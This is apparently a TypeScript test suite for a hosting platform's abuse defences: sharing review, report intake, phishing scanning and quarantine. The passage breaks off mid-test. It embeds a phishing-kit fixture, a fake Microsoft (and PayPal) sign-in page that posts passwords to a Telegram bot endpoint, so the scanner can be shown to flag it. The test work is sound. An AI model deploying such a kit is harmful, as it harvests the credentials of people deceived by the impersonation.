import { afterAll, afterEach, beforeAll, describe, expect, test } from "bun:test";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { SqliteAdapter } from "../db/adapter.ts";
import { migrate } from "../db/migrate.ts";
import type { Email } from "../mailer.ts";
import { createControlPlaneHandler } from "../server.ts";
import { IapSseHub } from "../sse.ts";
import { ControlPlaneStore, type UserRecord } from "../store/index.ts";

const BASE = "http://localhost:4000";
const OPERATOR = "ops@easier.test";

const PHISHING_HTML = `<!doctype html>
<html>
<head><title>Sign in to your Microsoft account</title></head>
<body>
  <h1>Microsoft</h1>
  <form method="POST" action="https://api.telegram.org/bot123456:ABC-DEF/sendMessage">
    <input type="email" name="email" />
    <input type="password" name="password" />
    <button type="submit">Sign in</button>
  </form>
</body>
</html>`;

const CLEAN_HTML = "<!doctype html><html><body><h1>Hello world</h1></body></html>";

let dir: string;
let store: ControlPlaneStore;
let handle: (req: Request) => Promise<Response>;
let sentEmails: Email[] = [];
let n = 0;

beforeAll(async () => {
  process.env["EASIER_DEV_AUTH"] = "true";
  process.env["EASIER_DEV_MODE"] = "true";
  process.env["EASIER_OPERATOR_EMAILS"] = OPERATOR;
  dir = mkdtempSync(join(tmpdir(), "easier-abuse-routes-"));
  store = await ControlPlaneStore.open({ dbPath: ":memory:", storageDir: join(dir, "storage"), appDomain: "localhost" });
  handle = createControlPlaneHandler(store, new IapSseHub(store.db), {
    iapPort: 8080,
    webOrigin: "http://localhost:3000",
    emailSender: async (msg) => {
      sentEmails.push(msg);
      return "ses";
    },
  });
});

afterAll(() => {
  delete process.env["EASIER_OPERATOR_EMAILS"];
  rmSync(dir, { recursive: true, force: true });
});

afterEach(() => {
  sentEmails = [];
  process.env["EASIER_OPERATOR_EMAILS"] = OPERATOR;
});

type Body = Record<string, unknown>;

async function loginAs(email: string, actorType: "human" | "agent" = "human") {
  const res = await handle(
    new Request(`${BASE}/v1/auth/login`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ email, actor_type: actorType }),
    }),
  );
  const body = (await res.json()) as { token: string; user: UserRecord };
  const call = async (method: string, path: string, payload?: unknown) => {
    const r = await handle(
      new Request(`${BASE}${path}`, {
        method,
        headers: { Authorization: `Bearer ${body.token}`, "Content-Type": "application/json" },
        body: payload === undefined ? undefined : JSON.stringify(payload),
      }),
    );
    return { res: r, body: (await r.json()) as Body };
  };
  return { res, token: body.token, user: body.user, call };
}

async function createApp(caller: Awaited<ReturnType<typeof loginAs>>, prefix: string) {
  const { res, body } = await caller.call("POST", "/v1/apps", { name: `${prefix}-${++n}` });
  expect(res.status).toBe(201);
  return body["app"] as { id: string; slug: string; hostname: string };
}

describe("migration backfill for existing accounts", () => {
  test("pre-existing users are approved once on first migration; new users created afterwards are not", async () => {
    const db = new SqliteAdapter(":memory:");
    await db.exec(`
      CREATE TABLE users (
        id TEXT PRIMARY KEY,
        email TEXT NOT NULL UNIQUE,
        display_name TEXT NOT NULL,
        org_domain TEXT NOT NULL,
        session_ver BIGINT NOT NULL DEFAULT 1,
        created_at TEXT NOT NULL
      );
      INSERT INTO users (id, email, display_name, org_domain, session_ver, created_at)
      VALUES ('usr_legacy', 'legacy@gmail.com', 'Legacy', 'gmail.com', 1, '2026-01-01T00:00:00.000Z');
    `);
    await migrate(db, { defaultEnvId: "local" });
    const legacy = await db.get<{ public_sharing_approved_at: number; public_sharing_approved_by: string }>(
      "SELECT public_sharing_approved_at, public_sharing_approved_by FROM users WHERE id = 'usr_legacy'",
    );
    expect(Number(legacy?.public_sharing_approved_at)).toBeGreaterThan(0);
    expect(legacy?.public_sharing_approved_by).toBe("migration:existing");

    // A user created after the migration stays unapproved even if migrate() runs again on restart.
    await db.run(
      `INSERT INTO users (id, email, display_name, org_domain, session_ver, created_at)
       VALUES ('usr_new', 'new@gmail.com', 'New', 'gmail.com', 1, '2026-12-14T00:00:00.000Z')`,
    );
    await migrate(db, { defaultEnvId: "local" });
    const fresh = await db.get<{ public_sharing_approved_at: number }>(
      "SELECT public_sharing_approved_at FROM users WHERE id = 'usr_new'",
    );
    expect(Number(fresh?.public_sharing_approved_at)).toBe(0);
  });
});

describe("migration backfill retry", () => {
  const usersTable = `
    CREATE TABLE users (
      id TEXT PRIMARY KEY,
      email TEXT NOT NULL UNIQUE,
      display_name TEXT NOT NULL,
      org_domain TEXT NOT NULL,
      session_ver BIGINT NOT NULL DEFAULT 1,
      created_at TEXT NOT NULL,
      public_sharing_approved_at BIGINT NOT NULL DEFAULT 0
    );
    INSERT INTO users (id, email, display_name, org_domain, session_ver, created_at)
    VALUES ('usr_legacy', 'legacy@gmail.com', 'Legacy', 'gmail.com', 1, '2026-01-01T00:00:00.000Z');
  `;
  const approvedBy = async (db: SqliteAdapter) =>
    (await db.get<{ by: string }>("SELECT public_sharing_approved_by AS by FROM users WHERE id = 'usr_legacy'"))?.by;

  test("a run that stopped after adding the column (its pending marker kept) approves existing accounts on the next start", async () => {
    const db = new SqliteAdapter(":memory:");
    await db.exec(`${usersTable}
      CREATE TABLE migration_markers (name TEXT PRIMARY KEY, done_at BIGINT NOT NULL);
      INSERT INTO migration_markers (name, done_at) VALUES ('public_sharing_existing_approval_pending', 0);`);
    await migrate(db, { defaultEnvId: "local" });
    expect(await approvedBy(db)).toBe("migration:existing");
  });

  test("a database that already had the column is left alone (accounts since then, revocations)", async () => {
    const db = new SqliteAdapter(":memory:");
    await db.exec(usersTable);
    await migrate(db, { defaultEnvId: "local" });
    expect(await approvedBy(db)).toBe("");
  });
});

describe("public sharing guardrails", () => {
  test("free new accounts cannot make apps public, or org-wide on consumer email domains; company org & direct grants work", async () => {
    const company = await loginAs(`co-${++n}@acme.com`);
    const coApp = await createApp(company, "co-app");
    // Direct grant and company org-wide sharing succeed on a new account.
    expect((await company.call("PUT", `/v1/apps/${coApp.id}/shares`, { grant: { email: "bob@acme.com", role: "user" } })).res.status).toBe(200);
    expect((await company.call("PUT", `/v1/apps/${coApp.id}/shares`, { visibility: "org" })).res.status).toBe(200);
    // Making public is refused.
    const pubRefusal = await company.call("PUT", `/v1/apps/${coApp.id}/shares`, { visibility: "public" });
    expect(pubRefusal.res.status).toBe(403);
    expect(pubRefusal.body).toMatchObject({ error: "public_sharing_requires_review", reason: "public" });

    // Consumer domain (gmail.com): org-wide sharing is ALSO blocked.
    const consumer = await loginAs(`person-${++n}@gmail.com`);
    const gmailApp = await createApp(consumer, "gmail-app");
    expect((await consumer.call("PUT", `/v1/apps/${gmailApp.id}/shares`, { grant: { email: "friend@gmail.com", role: "user" } })).res.status).toBe(200);
    const orgRefusal = await consumer.call("PUT", `/v1/apps/${gmailApp.id}/shares`, { visibility: "org" });
    expect(orgRefusal.res.status).toBe(403);
    expect(orgRefusal.body).toMatchObject({
      error: "public_sharing_requires_review",
      reason: "consumer_org_domain",
      org_domain: "gmail.com",
    });

    // Pro (paid) still needs the review: paying isn't one (the owner's decision with billing).
    await store.quotas.setPlan(consumer.user.id, "pro", OPERATOR, "test paid plan");
    expect((await consumer.call("PUT", `/v1/apps/${gmailApp.id}/shares`, { visibility: "public" })).body).toMatchObject({
      error: "public_sharing_requires_review",
    });
    // An operator's plan (internal) passes automatically without operator review.
    await store.quotas.setPlan(consumer.user.id, "internal", OPERATOR, "test internal plan");
    expect((await consumer.call("PUT", `/v1/apps/${gmailApp.id}/shares`, { visibility: "org" })).res.status).toBe(200);
    expect((await consumer.call("PUT", `/v1/apps/${gmailApp.id}/shares`, { visibility: "public" })).res.status).toBe(200);
  });

  test("enforced on agent/MCP pre-check, approval decision, and GitHub PR preview ACL copies", async () => {
    const email = `agent-guard-${++n}@gmail.com`;
    const human = await loginAs(email);
    const agent = await loginAs(email, "agent");
    const app = await createApp(human, "agent-app");

    // Agent trying to widen to public or consumer org is refused immediately without creating an approval link.
    const agentPub = await agent.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "public" });
    expect(agentPub.res.status).toBe(403);
    expect(agentPub.body["error"]).toBe("public_sharing_requires_review");
    const agentOrg = await agent.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "org" });
    expect(agentOrg.res.status).toBe(403);
    expect(agentOrg.body["reason"]).toBe("consumer_org_domain");
    expect((await store.approvals.listPendingForOwner(human.user)).length).toBe(0);

    // If an approval link was created while approved, revoking approval before the human decides still refuses it.
    await store.abuse.approvePublicSharing(human.user.id, OPERATOR, "temp");
    const reqApproval = await agent.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "public" });
    expect(reqApproval.res.status).toBe(202);
    const approvalId = String(reqApproval.body["approval_id"]);
    await store.abuse.revokePublicSharing(human.user.id, OPERATOR, "revoked before approval");
    const decided = await human.call("POST", `/v1/approvals/${approvalId}/decide`, { decision: "approved" });
    expect(decided.res.status).toBe(403);
    expect(decided.body["error"]).toBe("public_sharing_requires_review");
    expect((await store.apps.getById(app.id))?.visibility).toBe("restricted");

    // GitHub PR preview: parent was made public while approved, then approval was revoked -> preview is capped to restricted.
    await store.abuse.approvePublicSharing(human.user.id, OPERATOR, "approved again");
    expect((await human.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "public" })).res.status).toBe(200);
    await store.abuse.revokePublicSharing(human.user.id, OPERATOR, "revoked before PR");
    const key = { parentAppId: app.id, repo: `github:${10000 + n}`, prNumber: 7 };
    const { generation } = await store.prPreviews.record(key, human.user, { action: "opened", at: 1_000 });
    const claim = await store.prPreviews.claim(key, human.user, `pr-7-${app.slug}`, generation);
    expect(claim.kind).toBe("ready");
    if (claim.kind === "ready") {
      expect(claim.app.visibility).toBe("restricted");
    }
  });

  test("user requests review -> operator receives email and approves -> public sharing works", async () => {
    const email = `review-${++n}@gmail.com`;
    const user = await loginAs(email);
    const ops = await loginAs(OPERATOR);
    const app = await createApp(user, "review-app");

    const meBefore = await user.call("GET", "/v1/me");
    expect(meBefore.body["public_sharing"]).toMatchObject({
      allowed: false,
      reason: "review_required",
      requested_at: null,
      consumer_org_domain: true,
    });

    // Request review -> emails operator
    const req1 = await user.call("POST", "/v1/me/public-sharing-review", { note: "Sharing a public conference schedule" });
    expect(req1.res.status).toBe(202);
    expect(sentEmails).toHaveLength(1);
    expect(sentEmails[0]!.to).toEqual([OPERATOR]);
    expect(sentEmails[0]!.text).toContain(email);
    expect(sentEmails[0]!.text).toContain("conference schedule");

    // Repeating within 24h is idempotent and does not re-email
    const req2 = await user.call("POST", "/v1/me/public-sharing-review", { note: "ping" });
    expect(req2.res.status).toBe(200);
    expect(req2.body["status"]).toBe("pending");
    expect(sentEmails).toHaveLength(1);

    // Non-operator is refused /v1/ops/abuse/overview
    expect((await user.call("GET", "/v1/ops/abuse/overview")).res.status).toBe(403);

    // Operator sees pending review and approves
    const overview = await ops.call("GET", "/v1/ops/abuse/overview");
    expect(overview.res.status).toBe(200);
    expect((overview.body["pending_reviews"] as Array<{ email: string }>).some((p) => p.email === email)).toBe(true);

    const approved = await ops.call("POST", `/v1/ops/abuse/accounts/${encodeURIComponent(email)}/approve-public-sharing`, {
      reason: "looks legit",
    });
    expect(approved.res.status).toBe(200);

    // User can now share publicly
    expect((await user.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "public" })).res.status).toBe(200);
  });
});

describe("abuse reporting", () => {
  test("GET /report & POST /report record report, email operator, protect private hosts, and drop honeypot spam", async () => {
    const owner = await loginAs(`owner-${++n}@acme.com`);
    await store.abuse.approvePublicSharing(owner.user.id, OPERATOR, "test");
    const pubApp = await createApp(owner, "pub-reported");
    await owner.call("PUT", `/v1/apps/${pubApp.id}/shares`, { visibility: "public" });
    const privApp = await createApp(owner, "priv-secret-name");

    // GET /report shows public app hostname, hides restricted app hostname
    const pubForm = await handle(new Request(`${BASE}/report?app=${encodeURIComponent(pubApp.id)}&path=/login`));
    expect(pubForm.status).toBe(200);
    const pubHtml = await pubForm.text();
    expect(pubHtml).toContain(pubApp.hostname);

    const privForm = await handle(new Request(`${BASE}/report?app=${encodeURIComponent(privApp.id)}`));
    expect(privForm.status).toBe(200);
    expect(await privForm.text()).not.toContain(privApp.hostname);

    // Untrusted origin refused
    const badOrigin = await handle(
      new Request(`${BASE}/report`, {
        method: "POST",
        headers: { Origin: "https://evil.example", "Content-Type": "application/x-www-form-urlencoded" },
        body: new URLSearchParams({ app: pubApp.id, reason: "phishing", details: "fake login" }),
      }),
    );
    expect(badOrigin.status).toBe(403);

    // Honeypot filled -> silent 200, no report or email
    const bot = await handle(
      new Request(`${BASE}/report`, {
        method: "POST",
        headers: { Origin: BASE, "Content-Type": "application/x-www-form-urlencoded" },
        body: new URLSearchParams({ app: pubApp.id, reason: "spam", website: "http://bot.example" }),
      }),
    );
    expect(bot.status).toBe(200);
    expect(sentEmails).toHaveLength(0);

    // Legitimate report -> recorded + operator emailed immediately + notified_at set
    const submit = await handle(
      new Request(`${BASE}/report`, {
        method: "POST",
        headers: {
          Origin: BASE,
          "Content-Type": "application/x-www-form-urlencoded",
          "X-Forwarded-For": "203.0.113.10",
        },
        body: new URLSearchParams({
          app: pubApp.id,
          host: pubApp.hostname,
          path: "/signin",
          reason: "phishing",
          details: "Impersonating bank login form",
          reporter_email: "reporter@example.com",
        }),
      }),
    );
    expect(submit.status).toBe(200);
    const receivedHtml = await submit.text();
    expect(receivedHtml).toContain("report received");
    expect(sentEmails).toHaveLength(1);
    expect(sentEmails[0]!.to).toEqual([OPERATOR]);
    expect(sentEmails[0]!.text).toContain(pubApp.hostname);
    expect(sentEmails[0]!.text).toContain("Impersonating bank login form");

    const ops = await loginAs(OPERATOR);
    const listed = await ops.call("GET", "/v1/ops/abuse/reports?status=open");
    const reports = listed.body["reports"] as Array<{ id: string; app_id: string; notified_at: number; page_path: string }>;
    const found = reports.find((r) => r.app_id === pubApp.id);
    expect(found).toBeDefined();
    expect(found!.notified_at).toBeGreaterThan(0);
    expect(found!.page_path).toBe("/signin");

    // Resolve report
    const resolved = await ops.call("POST", `/v1/ops/abuse/reports/${found!.id}/resolve`, {
      status: "resolved",
      note: "investigated",
    });
    expect(resolved.res.status).toBe(200);
    expect((resolved.body["report"] as { status: string }).status).toBe("resolved");
  });

  test("POST /v1/abuse/reports rate-limits repeated reports from one IP", async () => {
    const ip = "198.51.100.42";
    for (let i = 0; i < 5; i++) {
      const r = await handle(
        new Request(`${BASE}/v1/abuse/reports`, {
          method: "POST",
          headers: { "Content-Type": "application/json", "X-Forwarded-For": ip },
          body: JSON.stringify({ host: "phish.apps.easier.sh", reason: "phishing", details: `report ${i}` }),
        }),
      );
      expect(r.status).toBe(201);
    }
    // 6th-10th for different hosts succeed; 11th total hits per-IP hourly limit (10)
    for (let i = 5; i < 10; i++) {
      const r = await handle(
        new Request(`${BASE}/v1/abuse/reports`, {
          method: "POST",
          headers: { "Content-Type": "application/json", "X-Forwarded-For": ip },
          body: JSON.stringify({ host: `other-${i}.apps.easier.sh`, reason: "spam" }),
        }),
      );
      expect(r.status).toBe(201);
    }
    const limited = await handle(
      new Request(`${BASE}/v1/abuse/reports`, {
        method: "POST",
        headers: { "Content-Type": "application/json", "X-Forwarded-For": ip },
        body: JSON.stringify({ host: "one-more.apps.easier.sh", reason: "spam" }),
      }),
    );
    expect(limited.status).toBe(429);
  });

  test("operators are emailed about the first 30 user reports of the hour; later ones are recorded but not emailed", async () => {
    const since = new Date(Date.now() - 60 * 60 * 1000).toISOString();
    const row = await store.db.get<{ n: number }>(
      "SELECT COUNT(*) AS n FROM abuse_reports WHERE source = 'user' AND created_at >= ?",
      since,
    );
    const left = Math.max(0, 30 - Number(row?.n ?? 0));
    n++;
    const report = (i: number) =>
      handle(
        new Request(`${BASE}/v1/abuse/reports`, {
          method: "POST",
          headers: { "Content-Type": "application/json", "X-Forwarded-For": `192.0.2.${i % 250}, 198.18.${n % 250}.${i % 250}` },
          body: JSON.stringify({ host: `cap-${n}-${i}.apps.easier.sh`, reason: "spam" }),
        }),
      );
    for (let i = 0; i < left; i++) expect((await report(i)).status).toBe(201);
    expect(sentEmails).toHaveLength(left);
    const over = await report(left);
    expect(over.status).toBe(201);
    const body = (await over.json()) as { report: { id: string; notified: boolean } };
    expect(body.report.notified).toBe(false);
    expect(sentEmails).toHaveLength(left);
    expect((await store.abuse.getReport(body.report.id))?.notify_error).toBe("email_rate_limited");
  });

  test("the rate limit keys on the ALB's (rightmost) X-Forwarded-For entry, and a request without one shares a bucket", async () => {
    const report = (xff: string | null, i: number) =>
      handle(
        new Request(`${BASE}/v1/abuse/reports`, {
          method: "POST",
          headers: { "Content-Type": "application/json", ...(xff === null ? {} : { "X-Forwarded-For": xff }) },
          body: JSON.stringify({ host: `spoof-${n}-${i}.apps.easier.sh`, reason: "spam" }),
        }),
      );
    n++;
    for (let i = 0; i < 10; i++) expect((await report(`10.0.0.${i}, 203.0.113.9`, i)).status).toBe(201);
    expect((await report("10.9.9.9, 203.0.113.9", 10)).status).toBe(429);
    // IPv6 addresses in one /64 are one reporter.
    for (let i = 0; i < 10; i++) expect((await report(`2001:db8:1:2::${i + 1}`, 20 + i)).status).toBe(201);
    expect((await report("2001:db8:1:2:ffff::1", 30)).status).toBe(429);
    for (let i = 0; i < 10; i++) expect((await report(null, 40 + i)).status).toBe(201);
    expect((await report(null, 50)).status).toBe(429);
  });
});

describe("deploy-time phishing scan", () => {
  test("refuses phishing deploy on a public app, files a report, emails operators; operator can clear the app", async () => {
    const owner = await loginAs(`scan-pub-${++n}@acme.com`);
    const ops = await loginAs(OPERATOR);
    await store.abuse.approvePublicSharing(owner.user.id, OPERATOR, "test");
    const app = await createApp(owner, "scan-pub");
    expect((await owner.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "public" })).res.status).toBe(200);

    const blocked = await owner.call("POST", `/v1/apps/${app.id}/deploy`, {
      files: { "index.html": PHISHING_HTML },
    });
    expect(blocked.res.status).toBe(422);
    expect(blocked.body["error"]).toBe("content_flagged");
    expect(typeof blocked.body["report_id"]).toBe("string");
    expect((await store.apps.getById(app.id))?.active_release_id).toBe("");
    expect(sentEmails).toHaveLength(1);
    expect(sentEmails[0]!.subject).toContain("[Easier scan]");

    // Operator clears the app -> deploy now succeeds
    const cleared = await ops.call("POST", `/v1/ops/abuse/apps/${app.id}/clear-flag`, { reason: "verified false positive" });
    expect(cleared.res.status).toBe(200);
    const allowed = await owner.call("POST", `/v1/apps/${app.id}/deploy`, {
      files: { "index.html": PHISHING_HTML },
    });
    expect(allowed.res.status).toBe(200);

    // The clearance covers those findings only: a different kit is refused again, and the clearance ends.
    const otherKit = PHISHING_HTML.replace("Microsoft account", "PayPal account").replace("<h1>Microsoft</h1>", "<h1>PayPal</h1>");
    const refusedAgain = await owner.call("POST", `/v1/apps/${app.id}/deploy`, { files: { "index.html": otherKit } });
    expect(refusedAgain.res.status).toBe(422);
    expect(refusedAgain.body["error"]).toBe("content_flagged");
    // The refused release never went live: the app isn't flagged, and the cleared findings still pass.
    expect((await store.apps.getById(app.id))?.content_flagged_at).toBe(0);
    expect((await owner.call("POST", `/v1/apps/${app.id}/deploy`, { files: { "index.html": PHISHING_HTML } })).res.status).toBe(200);
  });

  test("a release going live never lifts the flag while a newer flagged release may still go live (Council round 4)", async () => {
    const owner = await loginAs(`scan-pending-${++n}@acme.com`);
    await store.abuse.approvePublicSharing(owner.user.id, OPERATOR, "test");
    const app = await createApp(owner, "scan-pending");
    const enc = new TextEncoder();
    // A flagged release created (its pre-upload check flagged the app), still uploading or building.
    const record = (await store.apps.getById(app.id))!;
    const finding = { summary: "a password form posting to api.telegram.org (index.html)", fingerprint: "kit" };
    expect((await store.abuse.flagReleaseBeforePublish(app.id, finding, owner.user.email)).refused).toBe(false);
    // A clean release goes live between that check and the flagged release's creation (round 5): it lifts the flag,
    // and the creation flags the app again with the findings it stages.
    const clean = await store.releases.create(record, owner.user, { "index.html": enc.encode(CLEAN_HTML) }, { actorType: "human" });
    await store.releases.activate(record, clean, owner.user, "human", "deployed");
    expect((await store.apps.getById(app.id))?.content_flagged_at).toBe(0);
    const pending = await store.releases.create(
      record,
      owner.user,
      { "index.html": enc.encode(PHISHING_HTML) },
      { actorType: "human", contentFlag: finding },
    );
    expect((await store.apps.getById(app.id))?.content_flagged_at).toBeGreaterThan(0);

    // The older clean release going live again meanwhile: the flag stays, so the app can't be widened.
    await store.releases.activate((await store.apps.getById(app.id))!, clean, owner.user, "human", "deployed");
    expect((await store.apps.getById(app.id))?.content_flagged_at).toBeGreaterThan(0);
    const widen = await owner.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "public" });
    expect(widen.res.status).toBe(422);

    // Once the flagged one is gone (refused, failed or discarded), a clean release lifts the flag.
    await store.releases.discard(pending);
    await store.releases.activate((await store.apps.getById(app.id))!, clean, owner.user, "human", "deployed");
    expect((await store.apps.getById(app.id))?.content_flagged_at).toBe(0);

    // A flagged release created for an app that is public-like by now is refused with its creation.
    expect((await owner.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "public" })).res.status).toBe(200);
    const refused = await store.releases
      .create((await store.apps.getById(app.id))!, owner.user, { "index.html": enc.encode(PHISHING_HTML) }, {
        actorType: "human",
        contentFlag: finding,
      })
      .then(() => null, (e: { code?: string }) => e.code);
    expect(refused).toBe("content_flagged");
  });

  test("an operator's clear never lifts the flag while another flagged release may still go live (Council round 5)", async () => {
    const owner = await loginAs(`scan-clear-pending-${++n}@acme.com`);
    const ops = await loginAs(OPERATOR);
    await store.abuse.approvePublicSharing(owner.user.id, OPERATOR, "test");
    const app = await createApp(owner, "scan-clear-pending");
    const enc = new TextEncoder();
    // C (a mild finding) is live and flags the app; B (another finding) is still uploading or building.
    const live = { summary: "password input; brand impersonation: Google (index.html)", fingerprint: "mild" };
    const kit = { summary: "a password form posting to api.telegram.org (index.html)", fingerprint: "kit" };
    const record = (await store.apps.getById(app.id))!;
    const c = await store.releases.create(record, owner.user, { "index.html": enc.encode("<h1>c</h1>") }, { actorType: "human", contentFlag: live });
    await store.releases.activate(record, c, owner.user, "human", "deployed");
    await store.releases.create(record, owner.user, { "index.html": enc.encode(PHISHING_HTML) }, { actorType: "human", contentFlag: kit });
    expect((await store.apps.getById(app.id))?.content_flag_fingerprint).toBe("mild");

    // The operator clears C (the finding shown): the app stays flagged, now showing B's findings.
    expect((await ops.call("POST", `/v1/ops/abuse/apps/${app.id}/clear-flag`, { reason: "C is fine" })).res.status).toBe(200);
    const after = await store.apps.getById(app.id);
    expect(after?.content_flagged_at).toBeGreaterThan(0);
    expect(after?.content_flag_fingerprint).toBe("kit");
    expect((await owner.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "public" })).res.status).toBe(422);
  });

  test("a rollback to a flagged release is refused on a public app (Council round 1)", async () => {
    const owner = await loginAs(`scan-rb-${++n}@acme.com`);
    await store.abuse.approvePublicSharing(owner.user.id, OPERATOR, "test");
    const app = await createApp(owner, "scan-rb");
    const kit = await owner.call("POST", `/v1/apps/${app.id}/deploy`, { files: { "index.html": PHISHING_HTML } });
    expect(kit.res.status).toBe(200);
    const kitRelease = (kit.body["release"] as { id: string }).id;
    expect((await owner.call("POST", `/v1/apps/${app.id}/deploy`, { files: { "index.html": CLEAN_HTML } })).res.status).toBe(200);
    expect((await owner.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "public" })).res.status).toBe(200);
    sentEmails = [];

    const rolled = await owner.call("POST", `/v1/apps/${app.id}/rollback`, { release_id: kitRelease });
    expect(rolled.res.status).toBe(422);
    expect(rolled.body["error"]).toBe("content_flagged");
    expect((await store.apps.getById(app.id))?.active_release_id).not.toBe(kitRelease);
    expect(sentEmails).toHaveLength(1);
  });

  test("private deploy of flagged content succeeds but blocks making the app public until cleaned or cleared", async () => {
    const owner = await loginAs(`scan-priv-${++n}@acme.com`);
    await store.abuse.approvePublicSharing(owner.user.id, OPERATOR, "test");
    const app = await createApp(owner, "scan-priv");

    // Private deploy succeeds and flags the app (no operator email yet while private).
    const privDeploy = await owner.call("POST", `/v1/apps/${app.id}/deploy`, {
      files: { "index.html": PHISHING_HTML },
    });
    expect(privDeploy.res.status).toBe(200);
    expect((await store.apps.getById(app.id))?.content_flagged_at).toBeGreaterThan(0);
    expect(sentEmails).toHaveLength(0);

    // Trying to make it public is refused, files a scanner report, and emails operators.
    const shareRefused = await owner.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "public" });
    expect(shareRefused.res.status).toBe(422);
    expect(shareRefused.body["error"]).toBe("content_flagged");
    expect(typeof shareRefused.body["report_id"]).toBe("string");
    expect(sentEmails).toHaveLength(1);

    // Deploying clean content clears the flag and allows public sharing.
    const cleanDeploy = await owner.call("POST", `/v1/apps/${app.id}/deploy`, {
      files: { "index.html": CLEAN_HTML },
    });
    expect(cleanDeploy.res.status).toBe(200);
    expect((await store.apps.getById(app.id))?.content_flagged_at).toBe(0);
    expect((await owner.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "public" })).res.status).toBe(200);
  });
});

describe("operator quarantine and account suspension end-to-end", () => {
  test("operator quarantine blocks owner self-resume and emits IAP app.state; operator can resume", async () => {
    const owner = await loginAs(`quar-${++n}@acme.com`);
    const ops = await loginAs(OPERATOR);
    const app = await createApp(owner, "quar-app");

    const q = await ops.call("POST", `/v1/ops/abuse/apps/${app.id}/quarantine`, { reason: "phishing report" });
    expect(q.res.status).toBe(200);
    expect((await store.apps.getById(app.id))?.state).toBe("quarantined");
    expect((await store.apps.getById(app.id))?.operator_quarantined).toBe(true);

    // IAP outbox received app.state = quarantined
    const events = await store.db.all<{ event_json: string }>(
      "SELECT event_json FROM iap_events ORDER BY seq DESC LIMIT 10",
    );
    expect(events.some((e) => e.event_json.includes(`"app_id":"${app.id}"`) && e.event_json.includes(`"state":"quarantined"`))).toBe(true);

    // Owner cannot self-resume an operator-quarantined app
    const ownerResume = await owner.call("POST", `/v1/apps/${app.id}/resume`);
    expect(ownerResume.res.status).toBe(403);
    expect(ownerResume.body["error"]).toBe("operator_quarantined");

    // Operator can resume it
    const opsResume = await ops.call("POST", `/v1/ops/abuse/apps/${app.id}/resume`, { reason: "resolved" });
    expect(opsResume.res.status).toBe(200);
    expect((await store.apps.getById(app.id))?.state).toBe("active");
    expect((await store.apps.getById(app.id))?.operator_quarantined).toBe(false);
  });

  test("an operator hold covers the app's PR previews; a held parent's new previews never inherit its sharing", async () => {
    const owner = await loginAs(`quar-pr-${++n}@acme.com`);
    const ops = await loginAs(OPERATOR);
    await store.abuse.approvePublicSharing(owner.user.id, OPERATOR, "test");
    const app = await createApp(owner, "quar-pr");
    expect((await owner.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "public" })).res.status).toBe(200);
    const repo = `github:${20000 + n}`;
    const open = async (pr: number) => {
      const key = { parentAppId: app.id, repo, prNumber: pr };
      const { generation } = await store.prPreviews.record(key, owner.user, { action: "opened", at: 1_000 + pr });
      return store.prPreviews.claim(key, owner.user, `pr-${pr}-${app.slug}`, generation);
    };
    const first = await open(1);
    expect(first.kind).toBe("ready");
    const previewId = first.kind === "ready" ? first.app.id : "";
    expect((await store.apps.getById(previewId))?.visibility).toBe("public");

    expect((await ops.call("POST", `/v1/ops/abuse/apps/${app.id}/quarantine`, { reason: "phishing" })).res.status).toBe(200);
    const preview = await store.apps.getById(previewId);
    expect(preview?.state).toBe("quarantined");
    expect(preview?.operator_quarantined).toBe(true);

    // A held parent gets no new preview (checked in the claim, under the owner's lock).
    expect((await open(2)).kind).toBe("deleted");
  });

  test("a preview whose own release is flagged never inherits its parent's public sharing", async () => {
    const owner = await loginAs(`flag-pr-${++n}@acme.com`);
    await store.abuse.approvePublicSharing(owner.user.id, OPERATOR, "test");
    const app = await createApp(owner, "flag-pr");
    const key = { parentAppId: app.id, repo: `github:${30000 + n}`, prNumber: 3 };
    const { generation } = await store.prPreviews.record(key, owner.user, { action: "opened", at: 1_000 });
    const claim = await store.prPreviews.claim(key, owner.user, `pr-3-${app.slug}`, generation);
    expect(claim.kind).toBe("ready");
    if (claim.kind !== "ready") return;
    await store.abuse.flagAppContent(claim.app, "password input (index.html)", owner.user.email);

    expect((await owner.call("PUT", `/v1/apps/${app.id}/shares`, { visibility: "public" })).res.status).toBe(200);
    await store.apps.copyAclToPreview(app.id, claim.app.id);
    expect((await store.apps.getById(claim.app.id))?.visibility).toBe("restricted");
  });

  test("suspending an account revokes all tokens, blocks sign-in, quarantines all apps, and audits everything", async () => {
    const email = `bad-actor-${++n}@gmail.com`;
    const human = await loginAs(email, "human");
    const agent = await loginAs(email, "agent");
    const ops = await loginAs(OPERATOR);
    const app1 = await createApp(human, "bad-1");
    const app2 = await createApp(human, "bad-2");

    // Refuses to suspend an operator account
    const selfSuspend = await ops.call("POST", `/v1/ops/abuse/accounts/${encodeURIComponent(OPERATOR)}/suspend`, {
      reason: "oops",
    });
    expect(selfSuspend.res.status).toBe(400);
    expect(selfSuspend.body["error"]).toBe("cannot_suspend_operator");

    const sus = await ops.call("POST", `/v1/ops/abuse/accounts/${encodeURIComponent(email)}/suspend`, {
      reason: "hosting phishing kits",
    });
    expect(sus.res.status).toBe(200);
    expect(sus.body["revoked_tokens"]).toBeGreaterThanOrEqual(2);
    expect((sus.body["quarantined_apps"] as unknown[]).length).toBe(2);

    // Both apps are operator-quarantined
    for (const id of [app1.id, app2.id]) {
      const a = await store.apps.getById(id);
      expect(a?.state).toBe("quarantined");
      expect(a?.operator_quarantined).toBe(true);
    }

    // IAP outbox has user.revoked and app.state for both apps
    const outbox = await store.db.all<{ event_json: string }>(
      "SELECT event_json FROM iap_events ORDER BY seq DESC LIMIT 20",
    );
    expect(outbox.some((e) => e.event_json.includes(`"type":"user.revoked"`) && e.event_json.includes(human.user.id))).toBe(true);
